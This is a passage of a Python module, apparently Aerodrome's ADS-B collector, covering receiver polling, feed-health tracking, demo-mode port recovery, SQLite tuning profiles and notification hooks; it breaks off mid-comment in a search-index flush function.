# Version: 3.4.212
"""
collector.py — ADS-B data fetcher and classifier.

Polls your receiver, stores EVERY aircraft in the 'all_sightings' table,
and additionally tags military + watchlist matches into their own tables.
"""

import contextlib
import json
import logging
import math
import os
import pathlib
import re
import requests
import shutil
import sqlite3
import subprocess
import threading
import time
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple

# v2.79.0 (Phase 3 polish): centralized haversine. Pre-v2.79.0 the
# math lived inline at line ~2012; now it's in distance.py with the
# server-side haversine sites it shared semantics with.
from categorize import HELICOPTER_TYPES
from distance import haversine as _dist_haversine
from type_classes import PISTON_TYPES, TURBOPROP_TYPES
# v3.4.138: the shared hex→tail resolver queue. Imports nothing from this
# module at load time (its worker imports collector lazily), so no cycle.
import aircraft_age
import faa_types
import airport_events
import emergencies
import flights
import hexdb_resolver
# v3.4.150: the feeder's port is moved by Aerodrome's system helper.
import privhelper

logger = logging.getLogger("adsb.collector")


# v3.4.40: distinct exception type for the "URL is reachable but content
# isn't ADS-B" failure mode. Treated separately from ConnectionError
# (network down) and generic Exception (true unexpected error) so the
# log message and the user-facing notification can be specific about
# what's wrong — distinguishing "your receiver is unreachable" from
# "your receiver URL points at the wrong service" from "an unexpected
# error happened." All three flow through the same offline-threshold
# counter so a misconfiguration eventually triggers the same notify.
class _NonAdsbResponse(Exception):
    """Receiver URL returned 200 but the body isn't a recognizable
    ADS-B feed shape (HTML, non-JSON, or JSON without 'aircraft' key)."""
    pass


# =============================================================================
# Notification hooks
# =============================================================================
# The collector fires notifications for events like receiver offline, watchlist
# hits, new records, and so on. The notifier itself is managed by server.py
# (which owns the lifecycle — config reloads, install state, etc.). We keep a
# module-level reference that server.py can set after construction.
#
# All notifier interactions MUST be best-effort. If the notifier raises, we
# log and continue. Notifications must never break the collector.
_notifier = None  # type: Optional[Any]

# Track consecutive failed polls for receiver_offline / receiver_recovered
# detection. Resets to 0 on the first successful poll after an outage.
# We also remember whether we've already fired receiver_offline so we don't
# spam it every poll while the receiver stays down.
_consecutive_failed_polls = 0
_offline_notified = False
_last_offline_reason = ""  # The error message from the most recent failure


def get_collector_health():
    """v3.4.41: read-only snapshot of the collector's poll-failure state
    for the /api/status endpoint to surface on the Collector card.

    The Status page used to show only the SYMPTOM ("No data written
    yet" / "No writes in Xs") when the collector was wedged, which made
    diagnostic effort necessary to find the CAUSE (the user had to know
    to grep the journal log for the actual error). The collector
    already knows the cause — `_last_offline_reason` carries the most
    recent fetch-failure message, including the specific v3.4.40
    non-ADS-B detection text. This accessor exposes it cleanly so the
    Status card can render it inline.

    Returns a dict with three fields:
      - last_poll_error: str | None — the most recent fetch-failure
        message, or None if no failure has been seen since startup.
      - consecutive_failed_polls: int — failure-streak counter,
        gated against the offline-notification threshold internally.
      - offline_notified: bool — whether a receiver_offline notification
        has already fired for the current streak (resets when a
        successful poll lands).

    v3.4.178 adds what the card needs to name the other causes: the
    maintenance running now (`activity`), seconds since the last poll
    started, since the receiver last reported aircraft, since its message
    counter last moved, since its answer last changed (`_track_feed`), and
    the last poll that raised (`save_error`). server._collector_state picks
    the state.

    All of it reflects the current in-memory state; it is not
    persisted across restarts. After a service restart the streak
    counter is 0 and last_poll_error is empty regardless of the
    pre-restart state — the next poll re-evaluates from scratch.
    """
    now = time.monotonic()
    since = lambda t: None if t is None else round(now - t, 1)
    act = _activity
    save = _save_error
    return {
        "last_poll_error": _last_offline_reason or None,
        "consecutive_failed_polls": int(_consecutive_failed_polls),
        "offline_notified": bool(_offline_notified),
        # v3.4.178: why writes may have stopped (see server._collector_state).
        "activity": {"kind": act[0], "seconds": since(act[1])} if act else None,
        "last_poll_seconds_ago": since(_last_poll_at),
        "uptime_seconds": since(_LOADED_AT),
        "empty_seconds": since(_empty_since),
        "messages_static_seconds": since(_messages_moved_at),
        "feed_static_seconds": since(_feed_changed_at) if _feed_last else None,
        "save_error": None if not save else {
            "message": save["message"], "kind": save["kind"], "count": save["count"],
            "seconds_ago": since(save["at"])},
    }


# v3.4.178: what the Collector card needs to say why writes stopped. All times are
# time.monotonic() (the wall clock may be unset or jump at boot) and in-memory only.
_LOADED_AT = time.monotonic()
_activity = None              # (kind, started): maintenance that holds up collection
_last_poll_at = None          # when the last poll started
_empty_since = None           # first of an unbroken run of polls with no aircraft
_messages_last = None         # the feed's "messages" counter at the last poll
_messages_moved_at = None     # when that counter last changed
_feed_last = None             # (db_path, hash of the body) of the last poll with aircraft
_feed_changed_at = None       # when the receiver's answer last changed
_save_error = None            # {"message", "kind", "count", "at"}: polls that raised


def _track_feed(db_path, body, data, aircraft_count):
    """Note the receiver's answer. True when it is, byte for byte, the answer
    the last poll already stored: a stopped decoder whose last file is still
    being served. A live one differs every second (its clock and each
    aircraft's `seen`), so storing it again would only record the same
    positions as new sightings. An answer with no aircraft is never a repeat
    worth skipping (nothing is stored either way)."""
    global _feed_last, _feed_changed_at, _messages_last, _messages_moved_at, _empty_since
    global _repeat_logged
    t = time.monotonic()
    msgs = data.get("messages") if isinstance(data, dict) else None
    if isinstance(msgs, (int, float)) and not isinstance(msgs, bool):
        if msgs != _messages_last:
            _messages_last, _messages_moved_at = msgs, t
    else:
        _messages_last = _messages_moved_at = None
    if not aircraft_count:
        _feed_last, _feed_changed_at = None, t
        if _empty_since is None:
            _empty_since = t
        return False
    key = (db_path, hash(body))
    if key == _feed_last:
        if not _repeat_logged:
            _repeat_logged = True
            logger.warning("The receiver sent the same answer as the last poll, so its decoder may "
                           "have stopped. Aerodrome doesn't store a repeat; collection resumes when "
                           "the receiver's data changes.")
        return True
    if _repeat_logged:
        _repeat_logged = False
        logger.info("The receiver's data is changing again; collection resumed.")
    _feed_last, _feed_changed_at, _empty_since = key, t, None
    return False


_repeat_logged = False        # a run of repeats has been logged


@contextlib.contextmanager
def _maintenance(kind):
    """Mark database upkeep that holds up collection ('stats', 'index',
    'cleanup', or 'clock' while waiting for the system clock), so the Status
    page says so instead of "Stalled"."""
    global _activity
    previous = _activity
    _activity = (kind, time.monotonic())
    try:
        yield
    finally:
        _activity = previous


def _poll_error_kind(e):
    """A save failure's kind, for the Collector card's advice."""
    text = str(e).lower()
    errno_ = getattr(e, "errno", None)
    if "disk is full" in text or errno_ == 28:                       # ENOSPC
        return "disk_full"
    if "locked" in text or "busy" in text:
        return "locked"
    if "readonly" in text or "read-only" in text:
        return "readonly"
    if "malformed" in text or "not a database" in text:
        return "corrupt"
    if "disk i/o error" in text or errno_ == 5:                      # EIO
        return "io"
    return "other"


def _note_poll_error(e):
    global _save_error
    mod = type(e).__module__
    name = type(e).__name__ if mod in ("builtins", "__main__") else f"{mod}.{type(e).__name__}"
    count = (_save_error or {}).get("count", 0) + 1
    _save_error = {"message": f"{name}: {e}"[:300], "kind": _poll_error_kind(e),
                   "count": count, "at": time.monotonic()}


# v3.4.42: demo-mode auto-recovery state. The recovery walks the same
# port-fallback chain `install.sh --demo` uses (8080 → 8088 → 28080)
# and fires once per process lifetime. The once-per-process guard
# prevents loops: if recovery fails (sudoers misconfigured, all ports
# taken, write failure), the collector falls back to its normal
# non-ADS-B error path and the user can intervene manually. A service
# restart re-arms the guard, so a transient sudo/permission issue
# resolved out-of-band gets retried on the next boot.
_demo_recovery_attempted = False
_NON_ADSB_RECOVERY_THRESHOLD = 1   # consecutive failed polls before firing
_DEMO_FEEDER_PORT_CANDIDATES = (8080, 8088, 28080)
_FEEDER_UNIT_PATH = "/etc/systemd/system/aerodrome-synthetic-feeder.service"


def _set_receiver_port_in_yaml_text(text: str, new_port: int) -> Optional[str]:
    """v3.4.43: targeted line-edit of receiver.port in a YAML config file,
    preserving every other byte of the file (comments, ordering, blank
    lines, indent style, trailing comments on the changed line).

    Algorithm:
      1. Find the first top-level (indent=0) line whose key is 'receiver'.
      2. Within that section (lines whose indent is greater than the
         receiver: line's indent), find the first line whose key is 'port'.
      3. Replace that line's VALUE, preserving the 'port:' prefix, any
         whitespace after the colon, and any trailing inline comment.
      4. Return the full file text with the one line modified.

    Returns None if the structure didn't match (no top-level receiver
    block, no port key under it) so the caller can log a clear miss
    rather than silently writing a wrong file.

    Replaces the v3.4.42 yaml.safe_load + yaml.safe_dump round-trip,
    which worked for value-correctness but DESTROYED the file's
    comments, ordering, and human-authored structure. The example
    config has hundreds of lines of section headers and explanatory
    comments; round-tripping through PyYAML threw all of that away.
    This targeted-edit approach treats the file as text and only
    mutates the one byte range that actually needs changing.

    Limitations (acceptable for Aerodrome's schema):
      - Assumes 'port:' under 'receiver:' is unambiguous (Aerodrome's
        config has exactly one match, no nested sub-blocks under
        receiver containing their own port field).
      - Doesn't handle YAML flow-style ({receiver: {port: 8080}}).
        Aerodrome's example uses block style; flow style isn't
        emitted by anything we ship.
    """
    lines = text.splitlines(keepends=True)
    in_receiver = False
    receiver_indent = -1
    for i, line in enumerate(lines):
        stripped = line.rstrip("\r\n")
        # Skip blank + comment-only lines for the structural walk.
        body = stripped.strip()
        if not body or body.startswith("#"):
            continue
        indent = len(line) - len(line.lstrip())
        if not in_receiver:
            # Looking for the receiver: section header at top level.
            if indent == 0 and body.split(":", 1)[0].strip() == "receiver":
                in_receiver = True
                receiver_indent = indent
            continue
        # We're inside receiver. If indent dropped back to receiver's
        # level (or lower), we've exited the section without finding port.
        if indent <= receiver_indent:
            break
        # Inside receiver. Look for the port: line.
        key = body.split(":", 1)[0].strip()
        if key == "port":
            # Preserve prefix (indent + 'port:' + spaces) and any trailing
            # inline comment; only the numeric value is replaced.
            m = re.match(
                r"^(?P<prefix>\s*port\s*:\s*)(?P<val>\S+)(?P<tail>.*?)$",
                stripped,
            )
            if not m:
                return None
            # Reattach the original line ending.
            line_ending = line[len(stripped):] or "\n"
            lines[i] = f"{m.group('prefix')}{new_port}{m.group('tail')}{line_ending}"
            return "".join(lines)
    return None


def _port_in_use(port: int) -> bool:
    """Return True if `port` has a TCP listener anywhere on this host.

    Uses `ss -tln` (iproute2; present on every tier-1 distro). Falls
    back to True on error so a failed probe doesn't cause us to pick
    a port that's actually taken — better to skip a candidate than to
    collide on it.
    """
    try:
        out = subprocess.run(
            ["ss", "-tln"], capture_output=True, text=True, timeout=2,
        ).stdout
        # Each listening line includes ":PORT" in the Local Address column.
        # Match with regex so :8080 doesn't match :18080 etc.
        return bool(re.search(rf":{port}\s", out))
    except Exception:
        return True


def _attempt_demo_port_recovery(config: dict):
    """Once-per-process attempt to recover from the v3.4.40 non-ADS-B
    wedge state by walking the feeder-port fallback chain, moving the
    feeder to the free port (the system helper's feeder-set-port: the
    unit's --port, a daemon-reload and a feeder restart), then writing
    config.yaml and mutating in-memory config.

    Preconditions checked here (so callers can fire the trigger
    indiscriminately):
      1. We're in demo mode (config["demo"]["enabled"] is true).
      2. The feeder unit file exists at the expected path.
      3. We haven't already attempted recovery this process lifetime.

    On success: in-memory config is mutated so the NEXT poll uses the
    new URL without an aerodrome restart. The disk config.yaml is also
    updated so a future restart picks up the same port.

    Returns the new port on success, or None if recovery failed for
    any reason (preconditions, all ports taken, a helper failure, a
    write failure, etc). Logging is verbose so journal log shows what
    was attempted and why if anything didn't work.

    The once-per-process guard is set regardless of outcome, so we
    don't keep retrying a failing recovery in tight loop. A service
    restart re-arms the guard.
    """
    global _demo_recovery_attempted
    if _demo_recovery_attempted:
        return None
    # Set the guard NOW (not at end) so any early-return branches still
    # leave us in the don't-retry state.
    _demo_recovery_attempted = True

    # Precondition 1: demo mode
    if not bool((config.get("demo") or {}).get("enabled", False)):
        logger.debug("Auto-recovery skipped: not in demo mode")
        return None

    # Precondition 2: feeder unit file exists
    unit_path = pathlib.Path(_FEEDER_UNIT_PATH)
    if not unit_path.exists():
        logger.debug(
            "Auto-recovery skipped: feeder unit %s does not exist", unit_path
        )
        return None

    logger.info(
        "Auto-recovery: detected demo-mode non-ADS-B wedge; walking "
        "port candidates %s", list(_DEMO_FEEDER_PORT_CANDIDATES),
    )

    # Walk the port chain
    new_port = None
    for candidate in _DEMO_FEEDER_PORT_CANDIDATES:
        if not _port_in_use(candidate):
            new_port = candidate
            break

    if new_port is None:
        logger.error(
            "Auto-recovery failed: every candidate port in %s is in use. "
            "Manual intervention needed — choose a free port and edit "
            "/etc/systemd/system/aerodrome-synthetic-feeder.service "
            "(--port flag) plus /opt/aerodrome/config.yaml (receiver.port).",
            list(_DEMO_FEEDER_PORT_CANDIDATES),
        )
        return None

    logger.info("Auto-recovery: selected port %d", new_port)

    # Read + compute the config.yaml edit. If the structure can't be
    # found (malformed YAML, flow style, etc), abort — the feeder hasn't
    # been touched yet, so the install is still in the pre-recovery state
    # (consistent with itself, just wedged).
    cfg_path = pathlib.Path(config["data"].get("config_path") or "config.yaml")
    if not cfg_path.is_absolute():
        cfg_path = pathlib.Path(__file__).parent / cfg_path
    # v3.4.148: the config.yaml read-modify-write holds config_io's
    # CONFIG_LOCK (Settings saves run on other threads), and the new file is
    # staged before the feeder is touched (see _demo_port_recovery_write).
    import config_io
    staged = []
    with config_io.CONFIG_LOCK:
        try:
            port = _demo_port_recovery_write(config, cfg_path, new_port, staged)
        finally:
            for tmp in staged:            # not committed: drop the staged file
                config_io.discard(tmp)
    if port is not None:
        logger.info(
            "Auto-recovery: feeder moved to port %d. Next poll will use "
            "http://%s:%d%s — Status card should clear within ~%ds.",
            port, config["receiver"]["ip"], port,
            config["receiver"]["path"], config["receiver"]["poll_interval"],
        )
    return port


def _demo_port_recovery_write(config, cfg_path, new_port, staged):
    """The writes of _attempt_demo_port_recovery, under CONFIG_LOCK. Order:
    stage config.yaml (every step that can fail for lack of space) → the
    helper moves the feeder (unit, daemon-reload, restart; it puts the old
    port back if the feeder doesn't restart) → commit config.yaml (a
    rename) — so config.yaml changes only after the feeder moved, and a
    full disk aborts before the feeder is touched. `staged` holds a staged
    temp file until it is committed; the caller discards whatever is left
    in it. Returns the new port, or None.

    If the run stops between the helper and the commit, config.yaml keeps
    the old port while the feeder serves the new one; the next recovery
    run (the next start) finds that port busy too, picks the next free
    one and leaves the two in step again."""
    import config_io
    # v3.4.149: not while a restore waits for its restart — the restart
    # switches config.yaml to the backup's (and the feeder unit would then
    # disagree with it). The next poll after the restart tries again.
    try:
        import restore_io
        if restore_io.pending(config_io.install_dir_of(cfg_path)) is not None:
            logger.warning("Auto-recovery: a restore is waiting for the restart, so the "
                           "receiver port isn't changed now; it is retried after it.")
            return None
    except Exception:
        pass
    try:
        cfg_text = cfg_path.read_text()
    except Exception as e:
        logger.error("Auto-recovery: could not read config.yaml: %s", e)
        return None
    new_cfg_text = _set_receiver_port_in_yaml_text(cfg_text, new_port)
    if new_cfg_text is None:
        logger.error(
            "Auto-recovery: couldn't find receiver.port in config.yaml "
            "to edit (file may be malformed, in flow style, or missing "
            "the receiver section). Aborting BEFORE any writes so the "
            "install stays in its pre-recovery (consistent) state."
        )
        return None
    try:
        staged.append(config_io.stage_text(cfg_path, new_cfg_text))
    except (config_io.ConfigWriteError, ValueError) as e:
        logger.error("Auto-recovery: could not stage config.yaml (%s). Aborting "
                     "BEFORE any writes; the install is unchanged.", e)
        return None

    # config.yaml is staged. Now move the feeder: the helper checks the
    # unit is root's and has exactly one --port, swaps the number, reloads
    # systemd and restarts the feeder.
    try:
        privhelper.run_helper("feeder-set-port", str(new_port))
    except privhelper.HelperError as e:
        hint = ""
        if isinstance(e, privhelper.HelperUnavailable):
            hint = (f" Run `{e.command}` on this server (the command Aerodrome's Updates "
                    f"page shows) — it refreshes Aerodrome's system permissions only.")
        logger.error("Auto-recovery: couldn't move the demo feeder to port %d: %s.%s "
                     "config.yaml was left unchanged.", new_port, e, hint)
        return None

    # Write config.yaml. Pre-validated above, so this should succeed
    # unless something raced us to the file.
    try:
        config_io.commit(staged.pop(), cfg_path)
    except Exception as e:
        logger.error(
            "Auto-recovery: config.yaml write failed AFTER the feeder moved to "
            "port %d. Manual recovery: set receiver.port to %d in config.yaml "
            "and run 'sudo systemctl restart aerodrome'. Underlying error: %s",
            new_port, new_port, e,
        )
        return None

    # Mutate in-memory config so the NEXT poll uses the new URL without
    # waiting for an aerodrome restart. `config` is the same dict that
    # fetch_and_store reads `receiver` from on every poll (the run_collector
    # loop in main.py passes the same reference each tick), so this
    # mutation propagates.
    config["receiver"]["port"] = new_port
    return new_port


# v2.50.31: capacity-alert state machine. Updated by check_capacity_alerts()
# at most once every CAPACITY_CHECK_INTERVAL_SEC seconds (60s by default).
# Persisted only in memory — on restart, the next check re-evaluates and
# will fire a fresh alert if conditions are still tripped. That's the
# right behavior: we'd rather over-notify after a restart than silently
# fail to notify if the disk is genuinely full.
_capacity_state = {
    "alert_active": False,
    "reason": None,
    "fired_at": None,
}
_last_capacity_check_ts = 0
CAPACITY_CHECK_INTERVAL_SEC = 60

# v3.4.53: periodic query-planner stats refresh. The marker-gated ANALYZE
# in init_db runs once (fresh install / schema bump) and never again, so
# SQLite's planner statistics go stale as tables grow. Observed in
# practice on a 45-day-old install: plans built from first-week row counts
# mis-ordered a join in the Stats "top_aircraft" query, making a one-day
# windowed lookup run ~5s (slower than a 365-day count over the same
# table — the signature of a wrong plan). Through v3.4.140 this ran
# PRAGMA optimize, which only considers tables queried on the SAME
# connection — on this fresh connection it was a no-op, so the stats never
# moved (the 0x10000 "check all tables" flag needs SQLite 3.46; Ubuntu
# 24.04 ships 3.45). v3.4.141 to v3.4.189: a sampled ANALYZE of everything.
# v3.4.190: sampling doesn't make ANALYZE cheap. SQLite first counts each
# index's entries exactly, which reads every page of it; analysis_limit only
# bounds the sampling after that. On a Raspberry Pi 4 with an SD card and 25M
# sightings that was 2.5-4 minutes of reading with the write lock held, so no
# collection, at every start and every 6 hours (a warm cache hides it: 4 s).
# Now a table is analyzed again only when its size has changed by
# STATS_REANALYZE_FACTOR since its numbers were taken, which in steady state
# is never. Sizes come from rowids (two index seeks a table), and the size at
# each table's last ANALYZE is kept in _aerodrome_meta, so a restart analyzes
# nothing. The check runs at the first poll after a start, then every 6 hours.
_last_stats_optimize_ts = 0.0
STATS_OPTIMIZE_INTERVAL_SEC = 6 * 3600   # how often table sizes are checked
STATS_OPTIMIZE_ANALYSIS_LIMIT = 1000
STATS_REANALYZE_FACTOR = 2.0             # doubled or halved since its last ANALYZE
STATS_MIN_ROWS = 1000                    # below this any plan is fast
STATS_BIG_TABLE_ROWS = 1_000_000         # say so in the log before analyzing one
STATS_ROWS_KEY = "stats_rows"            # _aerodrome_meta: {table: rows at its last ANALYZE}

# v2.48.0: per-ICAO "last seen squawk" map used to detect EDGES into an
# emergency code (7500/7600/7700) rather than re-firing every poll while
# the aircraft stays in that state. Keyed by ICAO hex; value is the most
# recently observed squawk string (or "" if no squawk on last sighting).
# Not persisted across restarts — on restart every ongoing emergency
# squawker will fire once, which is the right default behavior.
_last_squawk_by_icao: Dict[str, str] = {}
# Canonical emergency-squawk set (mirrors server.py::EMERGENCY_SQUAWKS and
# templates/index.html::EMERGENCY_SQUAWKS). Kept in sync by value, not by
# code sharing — see CONTRIBUTING notes on squawk constants.
_EMERGENCY_SQUAWK_LABELS = {
    "7500": "HIJACK",
    "7600": "RADIO FAIL",
    "7700": "GENERAL EMERGENCY",
}


def set_notifier(notifier) -> None:
    """Called from server.py at startup and on config reload."""
    global _notifier
    _notifier = notifier


# v2.49.0: module-level DB path so resolve_icao_to_tail can read/write the
# persistent hexdb cache without every caller plumbing the path through.
# Set at startup via set_db_path() — same pattern as set_notifier().
_db_path: Optional[str] = None


def set_db_path(db_path: str) -> None:
    """Called from main.py at startup so resolve_icao_to_tail can persist
    its cache entries. Before this is called, the resolver falls back to
    in-memory-only _ICAO_CACHE behavior — useful during tests or any code
    path that imports collector without running init_db."""
    global _db_path
    _db_path = db_path


# --- SQLite tuning (v2.50.13) ---
# Pragmas like cache_size, mmap_size, and temp_store are PER-CONNECTION,
# so applying them at init_db time only would be useless — every read
# request opens its own connection. Every sqlite3.connect call in the
# codebase therefore goes through _open_db_conn() below, which applies
# the active tuning profile's pragmas before returning the connection.
#
# Profile is set from CONFIG['data']['tuning']['profile'] at startup
# via set_db_tuning_profile(). 'auto' resolves at connection time by
# reading /proc/meminfo and picking a profile sized to total system
# memory. The lookup is cheap (one read of a small kernel file) and
# bounded — fall through to 'balanced' on any error.

# Each profile bundles (cache_size_mib, mmap_size_mib, temp_store).
# temp_store: 0 = SQLite default (disk), 2 = memory.
TUNING_PROFILES: Dict[str, Dict[str, int]] = {
    "default":      {"cache_mib": 2,   "mmap_mib": 0,   "temp_store": 0},
    "conservative": {"cache_mib": 8,   "mmap_mib": 32,  "temp_store": 2},
    "balanced":     {"cache_mib": 32,  "mmap_mib": 128, "temp_store": 2},
    "aggressive":   {"cache_mib": 64,  "mmap_mib": 256, "temp_store": 2},
    "high_memory":  {"cache_mib": 128, "mmap_mib": 512, "temp_store": 2},
}

_db_tuning_profile: str = "auto"


def set_db_tuning_profile(profile: Optional[str]) -> None:
    """Called from server.py when CONFIG is loaded so subsequent
    _open_db_conn() calls apply the user's chosen profile. Falls back
    to 'auto' when called with None or an unknown name."""
    global _db_tuning_profile
    if not profile or (profile != "auto" and profile not in TUNING_PROFILES):
        profile = "auto"
    _db_tuning_profile = profile


# v2.60.1: receiver location used by the seen_aircraft.last_distance
# write path. Pushed in from server.py when CONFIG loads (and on
# config save when the user changes the receiver location). Both
# values None → distance is stored as NULL on each write (consistent
# with the receiver-not-configured semantics elsewhere in the app).
_receiver_lat: Optional[float] = None
_receiver_lon: Optional[float] = None


def set_receiver_location(lat: Optional[float], lon: Optional[float]) -> None:
    """Update the in-memory receiver location used by collector writes.
    Pass (None, None) when the receiver isn't configured. This is
    also a hot-update — calling it during runtime takes effect on
    the next position update."""
    global _receiver_lat, _receiver_lon
    _receiver_lat = lat
    _receiver_lon = lon


# v2.88.0: per-aircraft per-day session-tracking rollup config. Pushed
# in from server.py when CONFIG loads (and on config save when the user
# changes stats.timezone or stats.track_gap_minutes). Same shape as
# `set_receiver_location` above — push values from server, cache them
# here, use them on the per-poll write path that maintains
# aircraft_track_daily.
#
# `_session_tz_obj` caches the parsed ZoneInfo so we don't re-parse on
# every poll. None falls back to system local time (matching
# server._day_bounds_ts()'s behavior on empty/invalid tz config).
_session_tz_name: str = ""
_session_tz_obj: Optional[Any] = None  # zoneinfo.ZoneInfo or None
_session_gap_min: int = 5


def set_session_track_config(tz_name: Optional[str],
                              gap_minutes: Optional[int]) -> None:
    """Update the in-memory tz + gap_min used by the per-poll
    aircraft_track_daily write path. Called from server.py whenever
    CONFIG is loaded or reloaded. Re-parses the ZoneInfo object once
    so the per-poll path stays cheap. Empty/invalid tz_name falls
    back to system local time (matching server._day_bounds_ts()'s
    behavior). gap_minutes < 1 is clamped to 1."""
    global _session_tz_name, _session_tz_obj, _session_gap_min
    new_name = (tz_name or "").strip()
    if new_name != _session_tz_name or _session_tz_obj is None:
        _session_tz_name = new_name
        if new_name:
            try:
                from zoneinfo import ZoneInfo
                _session_tz_obj = ZoneInfo(new_name)
            except Exception:
                _session_tz_obj = None
        else:
            _session_tz_obj = None
    try:
        gm = int(gap_minutes) if gap_minutes is not None else 5
    except (ValueError, TypeError):
        gm = 5
    _session_gap_min = max(1, gm)


def _local_day_bucket(now_epoch: int) -> int:
    """Return the local-midnight epoch (seconds) for the day containing
    now_epoch. Uses the cached `_session_tz_obj` if set, else system
    local time. Matches the semantic of server._day_bounds_ts()[0] when
    called with now_epoch == time.time()."""
    if _session_tz_obj is not None:
        dt = datetime.fromtimestamp(now_epoch, tz=_session_tz_obj)
    else:
        # Naive datetime in system local time. .timestamp() on a naive
        # datetime treats it as local, which is what we want for the
        # system-tz fallback path.
        dt = datetime.fromtimestamp(now_epoch)
    midnight = dt.replace(hour=0, minute=0, second=0, microsecond=0)
    return int(midnight.timestamp())


def _compute_distance_km(ac_lat: Optional[float],
                          ac_lon: Optional[float]) -> Optional[float]:
    """Pure haversine, km. Returns None when any input is missing or
    the receiver location isn't configured. Used by the collector
    write path to populate seen_aircraft.last_distance.

    This duplicates server.py's _haversine intentionally — collector
    runs in its own thread and the server module isn't always loaded
    when the collector is the only active component (e.g. the
    test path that imports collector standalone). The function is
    a few lines; duplication is cheaper than the import dependency."""
    if (_receiver_lat is None or _receiver_lon is None or
            ac_lat is None or ac_lon is None):
        return None
    R = 6371.0
    phi1, phi2 = math.radians(_receiver_lat), math.radians(ac_lat)
    dphi = math.radians(ac_lat - _receiver_lat)
    dlam = math.radians(ac_lon - _receiver_lon)
    a = math.sin(dphi / 2) ** 2 + math.cos(phi1) * math.cos(phi2) * math.sin(dlam / 2) ** 2
    return 2 * R * math.asin(math.sqrt(a))


def _detect_auto_db_profile() -> str:
    """Pick a tuning profile based on total system memory. Linux-only
    (Aerodrome is Linux-only), reads /proc/meminfo. Falls through to
    'balanced' on any read failure or weirdness."""
    try:
        with open("/proc/meminfo", "r") as f:
            for line in f:
                if line.startswith("MemTotal:"):
                    kb = int(line.split()[1])
                    gb = kb / (1024 * 1024)
                    if gb < 1.5:
                        return "conservative"   # Pi class
                    if gb < 6:
                        return "balanced"        # 2-4 GB SBC / VPS
                    if gb < 24:
                        return "aggressive"      # 8-16 GB workstation
                    return "high_memory"         # 24+ GB
                    break
    except (OSError, ValueError, IndexError):
        pass
    return "balanced"


def _resolve_db_tuning_profile() -> str:
    """Returns the concrete profile name to apply. Resolves 'auto' to
    a memory-sized profile; passes through any explicit profile name."""
    p = _db_tuning_profile
    if p == "auto":
        return _detect_auto_db_profile()
    if p in TUNING_PROFILES:
        return p
    return "balanced"


def _open_db_conn(db_path, **kwargs) -> sqlite3.Connection:
    """Open a SQLite connection with the active tuning profile's pragmas
    applied. All call sites in the codebase that previously called
    _open_db_conn() directly should go through this helper so cache
    sizing, memory-mapping, and temp-store policy are uniform.

    Pragmas are silently best-effort — on a corrupt or read-only DB they
    might fail, but that's the connection's problem, not ours; the
    failure surfaces on the next real query. We log the warning and
    return the connection regardless so the caller's error handling
    runs as designed."""
    conn = sqlite3.connect(db_path, **kwargs)
    profile_name = _resolve_db_tuning_profile()
    p = TUNING_PROFILES[profile_name]
    cache_kib = p["cache_mib"] * 1024
    mmap_bytes = p["mmap_mib"] * 1024 * 1024
    try:
        # Negative cache_size = "kibibytes of memory cap" (positive would
        # mean pages, which depends on page_size and is fiddlier).
        conn.execute(f"PRAGMA cache_size = -{cache_kib}")
        conn.execute(f"PRAGMA mmap_size = {mmap_bytes}")
        conn.execute(f"PRAGMA temp_store = {p['temp_store']}")
    except sqlite3.DatabaseError as e:
        # Don't log here — would spam at every connection open. The next
        # real query will surface any underlying issue.
        pass
    return conn


# Notifications raised during a poll wait here until the poll has finished: a send
# can take 5 s, and the poll's write transaction was open, so a slow or unreachable
# notification server kept every other writer out of the database. Per-thread, so
# only the collector's own notifications wait.
_poll_notifications = threading.local()


def _safe_notify(event: str, title: str, body: str, **kwargs) -> None:
    """Best-effort call to the notifier. Never raises."""
    if _notifier is None:
        return
    pending = getattr(_poll_notifications, "pending", None)
    if pending is not None:
        pending.append((event, title, body, kwargs))
        return
    try:
        _notifier.notify(event, title, body, **kwargs)
    except Exception as e:
        logger.warning("Notifier threw (ignoring): %s", e)


def _watchlist_route_line(config: Dict, callsign: Optional[str]):
    """v3.4.168: when flightaware.watchlist_lookups is on (and a key is set), a
    callable for Notifier.notify(extra_line=...) that looks the flight up on
    FlightAware and returns "Route: KBOS Boston → KDEN Denver (FlightAware)".
    Notify calls it only for an alert that actually sends, so the cooldown
    keeps it to one lookup per alert. None when the setting is off."""
    fa_cfg = (config or {}).get("flightaware") or {}
    if not fa_cfg.get("watchlist_lookups") or not str(fa_cfg.get("api_key") or "").strip():
        return None
    cs = (callsign or "").strip().upper()
    if not cs:
        return None

    def line():
        import flightaware
        res = flightaware.shared(flightaware.state_path_for(config),
                                 db_path=(config.get("data") or {}).get("db_file")).lookup(fa_cfg, cs)
        if not isinstance(res, dict) or res.get("status") != "found":
            return None
        r = res.get("route") or {}
        o, d = r.get("origin") or {}, r.get("destination") or {}
        if not (o.get("icao") and d.get("icao")):
            return None

        def place(ap):
            return f"{ap['icao']} {ap.get('city') or ap.get('name') or ''}".strip()
        return f"Route: {place(o)} → {place(d)} (FlightAware)"
    return line


def _flush_dirty_to_fts(conn: sqlite3.Connection) -> int:
    """v2.51.0 Flavor C: flush rows marked fts_dirty=1 into seen_aircraft_fts.

    Returns the number of rows flushed (mostly for debug/logging). Safe
    to call on a DB without the FTS5 table or fts_dirty column — does
    nothing in that case (so pre-migration databases or test fixtures
    that don't set up search infrastructure don't break).

    Called once per fetch_and_store cycle, inside the cycle's
    transaction. Bounded by the number of changed rows, not total
    seen_aircraft size, thanks to the partial index on fts_dirty.
    """
    try:
        # Confirm the v2.51.0 schema exists. Both the FTS5 table and the
        # fts_dirty column have to be present for this to work.
        cur = conn.execute(
            "SELECT name FROM sqlite_master WHERE type='table' "
            "AND name='seen_aircraft_fts'"
        )
        if cur.fetchone() is None:
            return 0
        # PRAGMA returns no row if column doesn't exist
        cols = {r[1] for r in conn.execute("PRAGMA table_info(seen_aircraft)")}
        if "fts_dirty" not in cols:
            return 0

        n = conn.execute(
            "SELECT COUNT(*) FROM seen_aircraft WHERE fts_dirty = 1"
        ).fetchone()[0]
        if n == 0:
            return 0

        # Delete + re-insert pattern. FTS5's contentless table form
        # would be more efficient (uses UPDATE), but we picked the
        # simpler explicit form in the migration; sticking with
        # delete-then-insert for now and revisiting if it becomes
        # a bottleneck.
        conn.execute("""
            DELETE FROM seen_aircraft_fts
            WHERE rowid IN (SELECT rowid FROM seen_aircraft WHERE fts_dirty = 1)
        """)
        # v2.50.42: enrich the operator FTS column at flush time.
        # seen_aircraft.operator stores the 3-letter ICAO code ("UAL")
        # for a clean API/CSV shape, but for free-text search to match
